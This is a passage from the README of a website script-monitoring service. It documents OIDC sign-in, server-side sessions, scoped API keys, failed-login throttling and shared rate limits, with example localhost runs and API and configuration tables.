the demo site. Bob is in `engineering` and `shop-team`, so the page offers him the findings
actions on `demo` but not approvals:

![The triage page after signing in through the identity provider: Bob is named in the
header with his roles, and the approval controls are replaced by a note that approving
needs the admin role](docs/images/triage-sign-in.png)

Alice (`sec-admins`) then signed in the same way and approved a script. The page said
`Approved http://127.0.0.1:8000/js/app.js as oidc:alice@example.com. Recorded in the audit
trail.` A key gets the same answer from `/v1/whoami`, and a guessed code is refused by the
provider and counted against the address like a bad key:

```console
$ curl -s -H "authorization: Bearer $KEY" localhost:8080/v1/whoami
{"actor":"ci-reader","kind":"api_key","roles":[{"role":"reader","site":null}],"expires_at":null}
$ V=$(printf 'v%.0s' $(seq 43))    # any 43-character verifier
$ curl -s localhost:8080/triage/token -H 'content-type: application/json' \
    -d '{"code":"guess","code_verifier":"'$V'","redirect_uri":"http://localhost:8080/triage","nonce":"0123456789abcdef"}'
{"detail":"the identity provider refused the sign-in (invalid_grant: unknown or used code)"}
```

Setting it up with a real provider:

- Register a client for the page with the redirect URL `https://<your host>/triage`. Set
  `SENTINEL_TRIAGE_OIDC_REDIRECT_URL` if a proxy changes the host or adds a path prefix.
- With the default `SENTINEL_TRIAGE_OIDC_TOKEN=id_token`, the ID token's audience is the
  client id, so add it to `SENTINEL_OIDC_AUDIENCE`. The API refuses to start without it.
  For a provider that issues JWT access tokens for the API, use `access_token`.
- Make sure the token carries the role claim. Many providers need a scope (`groups`) or a
  mapper for that: add it to `SENTINEL_TRIAGE_OIDC_SCOPES`.
- `sentinel_triage_sign_ins_total{outcome}` counts sign-ins: `ok`, `refused`, `rejected`,
  `nonce`, `no_role`, `malformed`, `throttled` and `unavailable`.

Limits: without sessions a sign-in lasts as long as the token, often an hour. It was tested
against the toy issuer only, not against Keycloak, Entra or Okta.

#### Keeping people signed in

`SENTINEL_TRIAGE_SESSION_HOURS=8` keeps a sign-in for up to eight hours instead of one
token's lifetime. The provider's refresh token is kept on the server, and the page trades a
cookie for a fresh token before the current one runs out:

- **The refresh token stays on the server**, sealed with the webhook keyring (AES-256-GCM,
  bound to its row and field) in `triage_sessions`. Sessions need a keyring, so a copy of
  the database alone renews nothing; the API refuses to start without one.
- **The browser holds a random 256-bit handle** in a cookie that scripts can't read
  (`HttpOnly`), sent only to `/triage/session` (`Path`), never on a request another site
  starts (`SameSite=Strict`), and over HTTPS only (`Secure`, except on plain HTTP to
  localhost). Only its SHA-256 is stored. `/v1` never reads the cookie: the page still
  sends the token as a bearer.
- **`POST /triage/session`** (JSON only) renews. While the last token handed out has more
  than 90 seconds left, another tab gets that one. Otherwise the service refreshes at the
  provider and keeps the refresh token it sends back if the provider rotates them. Renewals
  of one session are serialised (a row lock on PostgreSQL, a lock in the process too). So
  tabs and replicas renewing at the same moment never present one refresh token twice,
  which strict providers take as theft and answer by revoking the grant.
- **A renewal is checked like a sign-in.** The token is accepted as the API accepts tokens
  and still gives a role under the current role map. It names the same person (`sub`), and
  a renewed ID token that carries a nonce repeats the sign-in's. Anything else ends the
  session, and so does a provider that no longer honours the grant (a revoked session, a
  disabled account). A provider that can't be reached answers `503` and keeps the session.
- **Sessions end** after `SENTINEL_TRIAGE_SESSION_HOURS`, or when no open page has renewed
  them for `SENTINEL_TRIAGE_SESSION_IDLE_MINUTES` (default 60). An open page renews before
  that. Signing out (`DELETE /triage/session`) deletes the session and revokes the refresh
  token at the provider when it names a revocation endpoint (RFC 7009).
- **The page** renews on its own, resumes in a new tab or after a reload without a trip to
  the provider, and says so when a session has ended.

A real run against the toy issuer, started with `--token-ttl 100` so a renewal has to go
to the provider within seconds. The browser's half (PKCE and the provider's form) was done
with `curl` as well:

```console
$ curl -s localhost:8080/triage/config | jq .sign_in.sessions
true
$ curl -si -c jar localhost:8080/triage/token -H "content-type: application/json" -d "{\"code\":\"$CODE\",...}"
set-cookie: sentinel_triage_session=…; HttpOnly; Max-Age=28800; Path=/triage/session; SameSite=strict
{
  "actor": "oidc:alice@example.com",
  "expires_at": "2027-01-02T10:10:18+00:00",
  "session": {
    "expires_at": "2027-01-02T18:08:38.415674+00:00",
    "renew_at": "2027-01-02T10:09:18+00:00"
  },
  "token": "eyJhbGciOiJFUzI1…"
}
$ curl -s -b jar -X POST localhost:8080/triage/session -H "content-type: application/json" -d "{}"   # a second tab, right away
{"same_token":true,"expires_at":"2027-01-02T10:10:18+00:00"}
$ sqlite3 demo.db "select actor, refresh_token, token from triage_sessions"   # cut short
oidc:alice@example.com|sealed:v1:k1:RcebbhRqN…|sealed:v1:k1:J0ctPFuDn…
$ curl -s -b jar -X POST localhost:8080/triage/session -H "content-type: application/json" -d "{}"   # 12 s later: under 90 s left
{"same_token":false,"expires_at":"2027-01-02T10:10:30+00:00"}
$ curl -s localhost:8080/v1/whoami -H "authorization: Bearer $NEW_TOKEN"
{"actor":"oidc:alice@example.com","kind":"person","roles":[{"role":"admin","site":null}],"expires_at":"2027-01-02T10:10:30Z"}
$ curl -si -b jar -X DELETE localhost:8080/triage/session | head -1
HTTP/1.1 204 No Content
$ curl -s -b jar -X POST localhost:8080/triage/session -H "content-type: application/json" -d "{}"   # the same cookie, after signing out
{"detail":"this browser's session is not known (it ended, or was started elsewhere)","ended":"unknown"}
$ curl -s localhost:8080/metrics | grep ^sentinel_triage_sessions_total
sentinel_triage_sessions_total{outcome="started"} 1.0
sentinel_triage_sessions_total{outcome="reused"} 1.0
sentinel_triage_sessions_total{outcome="renewed"} 1.0
sentinel_triage_sessions_total{outcome="signed_out"} 1.0
sentinel_triage_sessions_total{outcome="unknown"} 1.0
```

(The `same_token` lines are `jq` comparing the answer's token with the sign-in's.) An
unknown handle counts against the address like a bad API key. With a real provider:

- Some providers only issue refresh tokens for the `offline_access` scope (Auth0, Okta):
  add it to `SENTINEL_TRIAGE_OIDC_SCOPES`. Without a refresh token the sign-in works as
  before and nothing is kept (`sentinel_triage_sessions_total{outcome="no_refresh_token"}`).
- Keep the provider's own session and refresh token lifetimes at least as long as
  `SENTINEL_TRIAGE_SESSION_HOURS`; the shorter one wins.
- Dropping a keyring key ends the sessions it sealed (`unreadable`): those people sign in
  again. Sessions are short-lived, so there is nothing to reseal.

Limits: a bearer already handed out stays valid until it expires, even after signing out,
as with any token. Script running on the API's origin can't read the cookie, but can ask
for a token while the page is open. Tested against the toy issuer only.

### The API

The API wants a key on every `/v1` request but the CSP collector. Keys are issued from the
CLI, straight into the database, and the token is shown once:

```console
$ uv run sentinel keys create alice@example.com --role admin
created admin key 'alice@example.com'
token: sst_5582be1c4ecc_zsxw…
Store it now; it is not shown again. Send it as 'Authorization: Bearer <token>'.
$ uv run sentinel keys create dashboard --role reader --expires-in-days 90 --token-only
sst_40d554d2e7aa_z4w1…
```

Then run the API (interactive docs, with an "Authorize" button, at
`http://127.0.0.1:8080/docs`):

```console
$ uv run sentinel serve --port 8080
$ curl -s localhost:8080/v1/sites
{"detail":"this endpoint needs an API key: 'Authorization: Bearer <key>'"}
$ curl -s -X POST localhost:8080/v1/sites -H "authorization: Bearer $DASHBOARD" \
    -H 'content-type: application/json' \
    -d '{"name":"blog","allowed_origins":["https://Blog.Example.com:443/"],"scan_interval_hours":24}'
{"detail":"the API key 'dashboard' has the reader role; this needs admin"}
$ curl -s -X POST localhost:8080/v1/sites -H "authorization: Bearer $ALICE" \
    -H 'content-type: application/json' \
    -d '{"name":"blog","allowed_origins":["https://Blog.Example.com:443/"],"scan_interval_hours":24}' \
    | jq '{name, allowed_origins, scan_interval_hours}'
{
  "name": "blog",
  "allowed_origins": [
    "https://blog.example.com"
  ],
  "scan_interval_hours": 24
}
```

Decisions are recorded under the key's name, and a request can't name someone else:

```console
$ curl -s -X POST localhost:8080/v1/sites/demo/scripts/$TAG_ID/approve \
    -H "authorization: Bearer $ALICE" -H 'content-type: application/json' \
    -d '{"justification":"Analytics vendor ships weekly; covered by contract","scope":"any_version"}' \
    | jq '{status, status_reason, decided_by}'
{
  "status": "approved",
  "status_reason": "approved by alice@example.com for any version",
  "decided_by": "alice@example.com"
}
$ curl -s -X POST localhost:8080/v1/sites/demo/scripts/$TAG_ID/reject \
    -H "authorization: Bearer $ALICE" -H 'content-type: application/json' \
    -d '{"actor":"bob","reason":"x"}'
{"detail":"the actor is the API key's name ('alice@example.com'); leave actor out or send the same name"}
$ curl -s -H "authorization: Bearer $DASHBOARD" 'localhost:8080/v1/sites/demo/audit?limit=1' \
    | jq '.events[0] | {seq, action, actor, from_status, to_status}'
{
  "seq": 4,
  "action": "script.approved",
  "actor": "alice@example.com",
  "from_status": "pending",
  "to_status": "approved"
}
```

Keys can be listed (never their tokens) and revoked:

```console
$ uv run sentinel keys revoke dashboard
revoked key 'dashboard' at 2026-12-03T10:31:42.717268+00:00
$ uv run sentinel keys list
alice@example.com        admin     active   sst_5582be1c4ecc…  last used 2026-12-03T10:31:35.804773+00:00
dashboard                reader    REVOKED  sst_40d554d2e7aa…  last used 2026-12-03T10:31:35.787516+00:00
$ curl -s -H "authorization: Bearer $DASHBOARD" localhost:8080/v1/sites
{"detail":"the API key was revoked"}
```

And `/metrics` saw all of it, by route template:

```console
$ curl -s localhost:8080/metrics | grep -E '^sentinel_(http_requests_total|auth_failures_total)'
sentinel_http_requests_total{method="GET",route="/v1/sites",status="401"} 1.0
sentinel_http_requests_total{method="POST",route="/v1/sites",status="403"} 1.0
sentinel_http_requests_total{method="POST",route="/v1/sites",status="201"} 1.0
sentinel_http_requests_total{method="GET",route="/v1/sites/{name}/scripts",status="200"} 1.0
sentinel_http_requests_total{method="POST",route="/v1/sites/{name}/scripts/{script_id}/approve",status="200"} 1.0
sentinel_http_requests_total{method="POST",route="/v1/sites/{name}/scripts/{script_id}/reject",status="422"} 1.0
sentinel_http_requests_total{method="GET",route="/v1/sites/{name}/audit",status="200"} 1.0
sentinel_auth_failures_total{reason="missing"} 1.0
sentinel_auth_failures_total{reason="forbidden"} 1.0
```

(Output above is from a real run against SQLite and the fixture shop, with the tokens cut
short; the JSON was piped through `jq`.)

A key can be limited to some sites. Here `shop-team` reaches `shop` only; `blog` looks as if
it didn't exist, and an endpoint that covers every site is refused:

```console
$ uv run sentinel keys create shop-team --role operator --site shop
created operator key 'shop-team' for shop
token: sst_7b2ce797664c_xW3X…
Store it now; it is not shown again. Send it as 'Authorization: Bearer <token>'.
$ SENTINEL_AUTH_FAILURE_BURST=5 uv run sentinel serve --port 8080
$ curl -s -H "authorization: Bearer $TEAM" localhost:8080/v1/sites | jq -c "[.sites[].name]"
["shop"]
$ curl -s -H "authorization: Bearer $TEAM" localhost:8080/v1/sites/blog
{"detail":"site 'blog' not found"}
$ curl -s -X POST -H "authorization: Bearer $TEAM" localhost:8080/v1/sites/shop/schedule/pause | jq -c "{site, paused}"
{"site":"shop","paused":true}
$ curl -s -X POST -H "authorization: Bearer $TEAM" localhost:8080/v1/sites/blog/schedule/pause
{"detail":"site 'blog' not found"}
$ curl -s -H "authorization: Bearer $TEAM" localhost:8080/v1/csp/ingest
{"detail":"the API key 'shop-team' is limited to some sites; this endpoint covers every site and needs a key that isn't"}
$ curl -s -H "authorization: Bearer $OPS" localhost:8080/v1/schedules | jq -c "[.schedules[] | {site, paused}]"
[{"site":"blog","paused":false},{"site":"shop","paused":true}]
$ uv run sentinel keys list
ops                      admin     active   sst_b3e915ce0825…  last used 2026-12-13T10:20:14.319327+00:00  all sites
shop-team                operator  active   sst_7b2ce797664c…  last used 2026-12-13T10:20:14.023705+00:00  sites: shop
```

`sentinel keys scope shop-team --site shop --site blog` replaces its sites and
`--all-sites` lifts the limit, both from the key's next request.

Failed attempts are throttled per client address. With `SENTINEL_AUTH_FAILURE_BURST=5`,
the sixth bad key in a row gets `429`, and so does a valid key from the same address until
the bucket refills (4 attempts a minute by default):

```console
$ for i in 1 2 3 4 5 6; do curl -s -o /dev/null -w "%{http_code} " -H "authorization: Bearer sst_000000000000_$(openssl rand -base64 32 | tr "+/" "-_" | tr -d =)" localhost:8080/v1/sites; done; echo
401 401 401 401 401 429 
$ curl -s -i -H "authorization: Bearer $OPS" localhost:8080/v1/sites | grep -iE "^(HTTP|retry-after)|detail"
HTTP/1.1 429 Too Many Requests
retry-after: 15
{"detail":"too many failed API key attempts from this address; try again later"}
$ curl -s localhost:8080/metrics | grep '^sentinel_auth_failures_total'
sentinel_auth_failures_total{reason="forbidden"} 3.0
sentinel_auth_failures_total{reason="unknown"} 5.0
sentinel_auth_failures_total{reason="throttled"} 2.0
```

(A real run against PostgreSQL 16; the token is cut short.)

#### Let people sign in with your identity provider

A shared key tells an assessor which key approved a script, not who did. With an OpenID
Connect issuer configured, the API also takes that issuer's tokens, and the audit trail
names the person. `examples/oidc_issuer.py` is a toy issuer that signs a token for anyone
who asks, to try it without an identity provider:

```console
$ python examples/oidc_issuer.py --port 9400 &
$ export SENTINEL_OIDC_ISSUER=http://127.0.0.1:9400 SENTINEL_OIDC_AUDIENCE=script-sentinel
$ export SENTINEL_OIDC_ROLE_MAP='admin=sec-admins; reader=engineering; operator@shop=shop-team'
$ uv run sentinel serve --port 8090 &
$ ALICE=$(curl -s 127.0.0.1:9400/token -d email=alice@example.com -d groups=sec-admins)
$ BOB=$(curl -s 127.0.0.1:9400/token -d email=bob@example.com -d groups=engineering -d groups=shop-team)
```

`sentinel oidc check` fetches the issuer's keys with the API's settings and says what a
token would give, without printing the token:

```console
$ uv run sentinel oidc check --token-file - <<< "$BOB"
issuer    http://127.0.0.1:9400
audience  script-sentinel
key       ca863e5a  ES256
actor     oidc:bob@example.com
expires   2026-12-19 10:58:14Z
role      reader on every site  (from 'engineering')
role      operator on site shop  (from 'shop-team')
```

Bob reads every site and operates one. Alice is an admin, and her change carries her name:

```console
$ curl -s -X POST -H "authorization: Bearer $BOB" localhost:8090/v1/sites/shop/schedule/pause | jq -c '{site, paused}'
{"site":"shop","paused":true}
$ curl -s -X POST -H "authorization: Bearer $BOB" localhost:8090/v1/sites/blog/schedule/pause
{"detail":"'oidc:bob@example.com' doesn't have the operator role on site 'blog'"}
$ curl -s -X POST -H "authorization: Bearer $BOB" localhost:8090/v1/sites/shop/policies \
    -H 'content-type: application/json' \
    -d '{"kind":"origin","match":"https://js.psp.example","justification":"PSP."}'
{"detail":"'oidc:bob@example.com' has these roles: reader, operator@shop; this needs admin"}
$ curl -s -H "authorization: Bearer $ALICE" localhost:8090/v1/sites/shop/audit | jq -c '.events[0] | {seq, action, actor}'
{"seq":1,"action":"policy.created","actor":"oidc:alice@example.com"}
```

A token made for another application is refused, and so is one signed with a key the
issuer has since replaced:

```console
$ OTHER=$(curl -s 127.0.0.1:9400/token -d email=alice@example.com -d groups=sec-admins -d aud=wiki)
$ curl -s -H "authorization: Bearer $OTHER" localhost:8090/v1/sites
{"detail":"the token was issued for another application"}
$ curl -s -X POST 127.0.0.1:9400/rotate
$ curl -s -H "authorization: Bearer $ALICE" localhost:8090/v1/sites
{"detail":"the token is signed with a key its issuer doesn't publish"}
```

(A real run against PostgreSQL 16; the last request came after the 30-second refresh
cooldown.) For a real provider, set the issuer to the exact `iss` of its tokens, the
audience to this service's client or API identifier, and the role claim to wherever it
puts groups (`realm_access.roles` for Keycloak's realm roles, for example). The service
doesn't run a login flow: a proxy such as oauth2-proxy or your provider's CLI gets the
token.

#### Share the limits between replicas

Both limits are per API process by default. Two replicas on ports 8081 and 8082, with a
CSP burst of 10 reports (`SENTINEL_CSP_BURST=10`, `SENTINEL_CSP_REPORTS_PER_MINUTE=6`) and
`SENTINEL_AUTH_FAILURE_BURST=5`, each allow the whole budget:

```console
$ for i in $(seq 12); do port=$((8081 + i % 2)); curl -s -o /dev/null -w "$port:%{http_code} " -H "content-type: application/csp-report" --data-binary @examples/csp-reports/report-uri.json localhost:$port/v1/reports/csp/shop; done; echo
8082:202 8081:202 8082:202 8081:202 8082:202 8081:202 8082:202 8081:202 8082:202 8081:202 8082:202 8081:202 
$ for i in 1 2 3 4 5 6 7; do port=$((8081 + i % 2)); curl -s -o /dev/null -w "$port:%{http_code} " -H "authorization: Bearer sst_000000000000_$(openssl rand -base64 32 | tr "+/" "-_" | tr -d =)" localhost:$port/v1/sites; done; echo
8082:401 8081:401 8082:401 8081:401 8082:401 8081:401 8082:401 
```

The same two replicas with `SENTINEL_LIMIT_STORE=database` (and `SENTINEL_CSP_LIMIT_LEASE=2`)
share one budget. Ten reports are accepted between them. The address is throttled after
the fifth failure plus one: 8081's last view of the bucket (one attempt left, from its own
previous failure) was under a second old, so it allowed one more. That one extra attempt per
replica per `SENTINEL_LIMIT_SYNC_SECONDS` is the price of not reading the database on every
request. `sentinel limits` shows the buckets and refills one:

```console
$ for i in $(seq 12); do port=$((8081 + i % 2)); curl -s -o /dev/null -w "$port:%{http_code} " -H "content-type: application/csp-report" --data-binary @examples/csp-reports/report-uri.json localhost:$port/v1/reports/csp/shop; done; echo
8082:202 8081:202 8082:202 8081:202 8082:202 8081:202 8082:202 8081:202 8082:202 8081:429 8082:202 8081:429 
$ for i in 1 2 3 4 5 6 7; do port=$((8081 + i % 2)); curl -s -o /dev/null -w "$port:%{http_code} " -H "authorization: Bearer sst_000000000000_$(openssl rand -base64 32 | tr "+/" "-_" | tr -d =)" localhost:$port/v1/sites; done; echo
8082:401 8081:401 8082:401 8081:401 8082:401 8081:401 8082:429 
$ curl -s -o /dev/null -w "%{http_code}\n" -H "authorization: Bearer $OPS" localhost:8081/v1/sites
429
$ uv run sentinel limits list
csp   shop       full in 99s
auth  127.0.0.1  full in 75s
$ uv run sentinel limits clear auth 127.0.0.1 && sleep 1
refilled the auth bucket for '127.0.0.1'
$ curl -s -o /dev/null -w "%{http_code}\n" -H "authorization: Bearer $OPS" localhost:8082/v1/sites
200
```

8082 accepted the eleventh report because it still held a leased token; 8081 found the
shared bucket empty. (Real runs against PostgreSQL 16.) The worker deletes full buckets on
each tick, and `sentinel limits prune` does it by hand.

## API

| Method | Path | Purpose |
| --- | --- | --- |
| `GET` | `/healthz` | Liveness |
| `GET` | `/readyz` | Readiness (database ping); `503` when the database is unreachable |
| `GET` | `/metrics` | Prometheus metrics (unless `SENTINEL_METRICS_ENABLED=false`) |
| `GET` | `/triage` | The triage page and its two assets (unless `SENTINEL_TRIAGE_UI_ENABLED=false`); it calls `/v1` with the key it is given |
| `GET` | `/triage/config` | Whether and where the page can send people to sign in (`sign_in` is null without `SENTINEL_TRIAGE_OIDC_CLIENT_ID`) |
| `POST` | `/triage/token` | Exchange the code the provider sent back (`code`, `code_verifier`, `redirect_uri`, `nonce`) for a checked token; JSON only, `no-store`, failures count against the address. With sessions it also sets the session cookie |
| `POST` | `/triage/session` | With `SENTINEL_TRIAGE_SESSION_HOURS`: a current token for the session the cookie names (reused while fresh, or refreshed at the provider); JSON only, `no-store`; an ended session is a `401` (`403` without a role) and clears the cookie |
| `DELETE` | `/triage/session` | Sign out: end the session and revoke its refresh token at the provider |
| `GET` | `/v1/whoami` | The caller's actor, kind (`api_key`, `person`, `anonymous`), every role held per site, and when the key or token expires |
| `POST` | `/v1/sites` | Register a site (`name`, `allowed_origins`, optional `scan_interval_hours`, `respect_robots`, `render_pages`) |
| `GET` | `/v1/sites` | List sites with page counts |
| `GET` | `/v1/sites/{name}` | One site |
| `PATCH` | `/v1/sites/{name}` | Change origins or interval (`409` if a page would fall off the allowlist) |
| `DELETE` | `/v1/sites/{name}` | Delete a site and everything recorded for it |
| `POST` | `/v1/sites/{name}/pages` | Register a page (`422` if it's off the allowlist) |
| `GET` | `/v1/sites/{name}/pages` | List pages |
| `DELETE` | `/v1/sites/{name}/pages?url=…` | Stop scanning a page |
| `POST` | `/v1/sites/{name}/scans` | Scan every page now; returns the scan with each page's snapshot and scripts and the findings it raised (`422` if the site has no pages) |
| `GET` | `/v1/sites/{name}/scans?limit=20` | Recent scans, newest first |
| `GET` | `/v1/scans/{id}` | One scan with its snapshots and script observations |
| `GET` | `/v1/sites/{name}/scripts` | The site's script inventory with authorization status, version count and current SRI value |
| `GET` | `/v1/sites/{name}/scripts/{id}` | One script with its version history (hashes, SRI, size, first and last seen) |
| `GET` | `/v1/sites/{name}/scripts/{id}/versions/{version_id}/content` | One version's body, as `text/plain` with `nosniff` and a sandboxing CSP |
| `POST` | `/v1/sites/{name}/scripts/{id}/approve` | Approve (`actor`, `justification`, `scope`: `pinned` or `any_version`); `422` for a pinned approval with no fetched body |
| `POST` | `/v1/sites/{name}/scripts/{id}/reject` | Reject (`actor`, `reason`); overrides every policy |
| `POST` | `/v1/sites/{name}/scripts/{id}/reset` | Withdraw the decision (`actor`, `reason`); `409` if there is none |
| `GET` | `/v1/sites/{name}/policies` | The site's policies, oldest first |
| `POST` | `/v1/sites/{name}/policies` | Add a policy (`kind`, `match`, `change`, `ignore_query`, `justification`, `actor`); returns the scripts whose status changed (`409` for a duplicate) |
| `DELETE` | `/v1/sites/{name}/policies/{id}?actor=…&reason=…` | Remove a policy; returns the scripts whose status changed |
| `GET` | `/v1/sites/{name}/audit?script_id=…&limit=100` | The audit trail, newest first |
| `GET` | `/v1/sites/{name}/audit/verify` | Recompute the hash chain: `ok`, events verified, head hash, first bad event |
| `GET` | `/v1/sites/{name}/findings?status=…&min_severity=…&scan_id=…&script_id=…&limit=50` | Findings, newest first |
| `GET` | `/v1/findings/{id}` | One finding with its evidence (reasons, pages, diff hunks, size and entropy, new hosts and URLs, the heuristics' signals and verdicts) |
| `POST` | `/v1/findings/{id}/acknowledge` | Acknowledge (`actor`, optional `note`); audited |
| `POST` | `/v1/findings/{id}/resolve` | Resolve (`actor`, `note` required); audited |
| `POST` | `/v1/findings/{id}/reopen` | Reopen (`actor`, optional `note`); audited |
| `GET` | `/v1/sites/{name}/scripts/{id}/diff?from=…&to=…&max_hunks=200` | Token diff between two versions (id, hex SHA-384 prefix or SRI prefix), with the signals the newer one added and the verdicts on them; defaults to the latest two |
| `GET` | `/v1/sites/{name}/scripts/{id}/inspect?version=…` | Run the skimmer heuristics on a version (default: the latest): signals with evidence, hidden hosts, verdicts and the worst severity; read-only |
| `POST` | `/v1/reports/csp/{name}` | Collect CSP reports (`application/csp-report` or `application/reports+json`); `202` with what was counted (or queued, in buffered and kafka modes) and dropped, `413`, `415`, `400`, `429` with `Retry-After`, or `503` with `Retry-After` when the buffer or the queue can't take them. `OPTIONS` answers CORS preflights for the site's own origins |
| `GET` | `/v1/sites/{name}/csp/violations?directive=…&disposition=…&blocked_host=…&since=…&order=last_seen\|count&limit=50` | Violation groups with totals |
| `GET` | `/v1/sites/{name}/csp/violations/{id}` | One group, with the violated policy |
| `GET` | `/v1/sites/{name}/csp/rollups?by=both\|directive\|blocked&hours=24&directive=…&disposition=…&limit=20` | Accepted reports over the last `hours` UTC hours by key, each with its count in the window before and a `new` flag, plus an hourly series |
| `GET` | `/v1/sites/{name}/csp/suggestion?page=…&granularity=origin\|directory\|url&nonce=…&from_reports=passive\|all\|none&min_reports=5&hours=168&report_uri=…` | A policy from the approved inventory and recent reports: the policy, ready-to-paste headers, each directive's sources with where they came from, excluded scripts, report candidates left out and why, SRI advice, warnings |
| `GET` | `/v1/sites/{name}/csp/compare?candidate=…` (plus the suggestion's parameters) | Every script on every page decided against the page's enforced and report-only policies, the suggestion and the candidate; per-policy tallies of approved scripts blocked and unapproved ones allowed; reports in the window evaluated against the suggestion and the candidate |
| `GET` | `/v1/sites/{name}/csp/checklist` (same parameters) | The rollout checklist: each step `pass`, `warn`, `fail` or `todo` with the items behind it, and `ready_to_enforce` |
| `GET` | `/v1/schedules` | Every site's schedule: next run, last success, failures, last error, `overdue` (no successful scan in 7 days) |
| `GET` | `/v1/sites/{name}/schedule` | One site's schedule |
| `POST` | `/v1/sites/{name}/schedule/pause` \| `resume` \| `run-now` | Stop or resume scheduled scans, or make the site due on the worker's next poll |
| `POST` | `/v1/webhooks` | Register a webhook (`name`, `url`, optional `site`, `events`, `min_severity`, `format`); `201` with the secret, shown only here |
| `GET` | `/v1/webhooks` | Webhooks, with a secret hint only, whether their URL and secret are stored `encrypted` and with which `key_ids`, and a `credentials_error` when they can't be opened |
| `GET`, `PATCH`, `DELETE` | `/v1/webhooks/{name}` | One webhook; change `url`, `events`, `min_severity`, `format`, `enabled`; remove it with its deliveries |
| `POST` | `/v1/webhooks/{name}/rotate-secret` | A new secret, returned once |
| `POST` | `/v1/webhooks/{name}/test` | Queue a `webhook.test` message for this webhook alone (`202`) |
| `GET` | `/v1/webhooks/{name}/deliveries?status=…&limit=50` | Deliveries, newest first: status, attempts, next attempt, last status code or error |
| `POST` | `/v1/deliveries/{id}/retry` | Send a failed delivery again (`409` if it was delivered) |
| `GET` | `/v1/alerts?site=…&kind=…&limit=50` | Alerts the outbox raised, newest first, with how many webhooks each went to |
| `GET` | `/v1/sites/{name}/evidence?since=…&until=…&days=90&format=json\|markdown` | The evidence document (JSON with its digest) or its Markdown report; times without a timezone are UTC; read-only |
| `POST` | `/v1/findings/{id}/explain?refresh=false` | The finding in plain language from the configured explainer: summary, details, recommendation, `explainer`, `cached`, and `fallback` when an LLM failed |
| `GET` | `/v1/csp/ingest` | This process's ingest mode; for buffered: pending, flushes, written, dropped, refused, last error; for kafka: messages and reports published, failures |

`PATCH /v1/sites/{name}` also accepts `respect_robots` and `render_pages`. In scan results
each page carries `render` (status, error, time, scripts added) when its site renders, and
each script `discovery` (`static`, `injected` or `imported`), `loaded_by` and `detached`.
Every `/v1` endpoint except the CSP collector needs `Authorization: Bearer <key>`: `GET`s
need a `reader` (webhook reads need an `admin`), scans, schedule changes, finding triage,
explanations, webhook tests and delivery retries need an `operator`, and everything else an
`admin`. A missing or bad key is `401`, a key without the role `403`. The `actor` field on
authorization and finding requests may be left out: the key's name is recorded. A scan
through the API runs inside the request; scheduled scans run in `sentinel worker`.

## Configuration

| Variable | Default | Meaning |
| --- | --- | --- |
| `SENTINEL_DATABASE_URL` | `postgresql+asyncpg://sentinel:sentinel@localhost:5432/sentinel` | SQLAlchemy async URL (`postgresql+asyncpg://…` or `sqlite+aiosqlite:///…`) |
| `SENTINEL_DEFAULT_SCAN_INTERVAL_HOURS` | `168` | Interval for sites that don't set one (1–168) |
| `SENTINEL_LOG_LEVEL` | `info` | `debug`, `info`, `warning` or `error` |
| `SENTINEL_AUTH_MODE` | `api_key` | `api_key`: `/v1` needs a bearer key (`sentinel keys create`) and the key's name is the audit actor. `off`: no authentication, requests name their actor (local trials only) |
| `SENTINEL_AUTH_FAILURE_BURST` | `20` | Failed API key attempts (malformed, unknown, revoked or expired) a client address may make before its requests get `429`, per API process unless the limits are shared; `0` turns the throttle off. Behind a proxy, set uvicorn's `FORWARDED_ALLOW_IPS` to the proxy's address so the client's address is used |
| `SENTINEL_AUTH_FAILURES_PER_MINUTE` | `4` | How fast a throttled address gets attempts back |
| `SENTINEL_AUTH_FAILURE_MAX_CLIENTS` | `10000` | Client addresses the throttle tracks at once |
| `SENTINEL_OIDC_ISSUER` | none | An OpenID Connect issuer whose tokens the API accepts next to API keys; must equal their `iss` exactly. HTTPS, except on localhost. Needs the next two |
| `SENTINEL_OIDC_AUDIENCE` | none | Comma-separated audiences; a token's `aud` must name one |
| `SENTINEL_OIDC_ROLE_MAP` | none | `ROLE[@SITE]=VALUE` entries separated by semicolons or newlines, matched against the role claim |
| `SENTINEL_OIDC_ROLE_CLAIM` | `groups` | The claim listing a person's groups or roles; a dotted path reaches into nested claims |
| `SENTINEL_OIDC_ACTOR_CLAIM` | `email` | The claim that names a person in the audit trail. Pick one people can't change themselves; an email marked unverified is refused |
| `SENTINEL_OIDC_JWKS_URL` | none | Where the issuer's keys are, if it has no discovery document |
| `SENTINEL_LIMIT_STORE` | `memory` | Where the CSP rate limit and the failed-key throttle count: `memory` (each API process its own) or `database` (one count shared by every replica, meant for PostgreSQL; each replica falls back to its own count while the database is unreachable) |
| `SENTINEL_LIMIT_SYNC_SECONDS` | `1` | With the database store: how long a replica reuses its last read of an address before reading it again (`0`: every request). Failures on other replicas show up within this long |
| `SENTINEL_METRICS_ENABLED` | `true` | Serve Prometheus metrics at `/metrics` on the API |
| `SENTINEL_TRIAGE_UI_ENABLED` | `true` | Serve the triage page at `/triage`. It has no access of its own: it signs in with a key or token and uses `/v1` |
| `SENTINEL_TRIAGE_OIDC_CLIENT_ID` | none | The client registered at the identity provider for the triage page; set, the page offers signing in through the provider. Needs `SENTINEL_OIDC_ISSUER` |
| `SENTINEL_TRIAGE_OIDC_CLIENT_SECRET` | none | The client's secret, for a confidential client. It stays on the server, which does the code exchange |
| `SENTINEL_TRIAGE_OIDC_SCOPES` | `openid email profile` | Scopes the page asks for; must include `openid`. Add what makes the provider include the role claim |
| `SENTINEL_TRIAGE_OIDC_TOKEN` | `id_token` | Which token the page uses as its bearer: `id_token` (the client id must then be in `SENTINEL_OIDC_AUDIENCE`) or `access_token` |
| `SENTINEL_TRIAGE_OIDC_REDIRECT_URL` | `/triage` on the request's address | The page's address as registered at the provider, for when a proxy changes the host or adds a prefix |
| `SENTINEL_TRIAGE_SESSION_HOURS` | `0` (off) | Keep sign-ins for up to this many hours (at most 720): the refresh token is sealed on the server and the page renews. Needs the client id and a webhook keyring |
| `SENTINEL_TRIAGE_SESSION_IDLE_MINUTES` | `60` | A session no open page has renewed for this long ends (5 to 1440) |
| `SENTINEL_WORKER_METRICS_PORT` | none | Serve the worker's metrics on this port (`--metrics-port` overrides it; `--metrics-host` binds, default `127.0.0.1`) |
| `SENTINEL_OTEL_EXPORTER` | `off` | `off`, `otlp` (OTLP over HTTP to `OTEL_EXPORTER_OTLP_ENDPOINT`, default `http://localhost:4318`) or `console`; needs the `otel` extra |
| `SENTINEL_OTEL_SERVICE_NAME` | `script-sentinel` | `service.name` on traces; the worker appends `-worker` |
